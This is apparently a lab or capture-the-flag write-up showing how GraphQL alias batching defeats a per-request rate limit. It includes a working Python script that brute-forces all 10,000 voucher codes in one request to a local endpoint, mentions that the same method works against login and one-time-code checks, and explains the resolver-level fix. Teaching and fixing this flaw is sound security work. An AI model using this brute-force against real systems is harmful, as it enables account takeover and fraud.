# GQL2: Batching defeats a rate limit

**Hint:** Gift vouchers are 4 digits, and you only get 10 tries a minute. Or do you? Count what the limit
counts.

## Exploit

`redeemVoucher` allows 10 attempts per minute, so trying all 10,000 codes one per request would take
over 16 hours. But GraphQL lets one request call the same mutation many times under different **aliases**:

```graphql
mutation {
  g0000: redeemVoucher(code: "0000") { ok flag }
  g0001: redeemVoucher(code: "0001") { ok flag }
  # ... all the way to g9999
}
```

Generate it and send it as one request:

```bash
python3 - <<'PY'
import json, os, urllib.request
query = "mutation {" + " ".join(f'g{n:04d}: redeemVoucher(code: "{n:04d}") {{ ok flag }}' for n in range(10_000)) + "}"
req = urllib.request.Request(
    "http://127.0.0.1:8000/graphql",
    data=json.dumps({"query": query}).encode(),
    headers={"Authorization": "Bearer " + os.environ["T"], "Content-Type": "application/json"},
)
data = json.load(urllib.request.urlopen(req))["data"]
print([(alias, r) for alias, r in data.items() if r and r["ok"]])
PY
```

One alias comes back `ok: true` with the flag. A JSON array of operations (`[{"query": ...}, {"query": ...}]`)
works the same way: the whole array counts as one request.

## Why it works

The rate limiter counts **HTTP requests**. That's how REST rate limits usually work, and for REST it's
close enough: one request, one action. In GraphQL one request can hold thousands of actions, through
aliases or batched arrays, and the limiter only sees one.

The same trick is used against login mutations, one-time-code checks and anything else protected by a
per-request limit.

## Fix

`graphql_api.py`, `redeem_voucher()`: the secure build counts **every guess**, inside the resolver,
wherever it came from. After 10, every further guess in that request (and the next minute) is refused,
even the right one.

The secure build also caps what one request may contain:

- at most 5 operations in a batched array;
- at most 100 fields and a depth of 6 per query;
- at most 10,000 characters of query text.

Those caps limit the damage, but on their own they'd still allow 30 or so guesses per request. Counting at
the resolver is what fixes it.
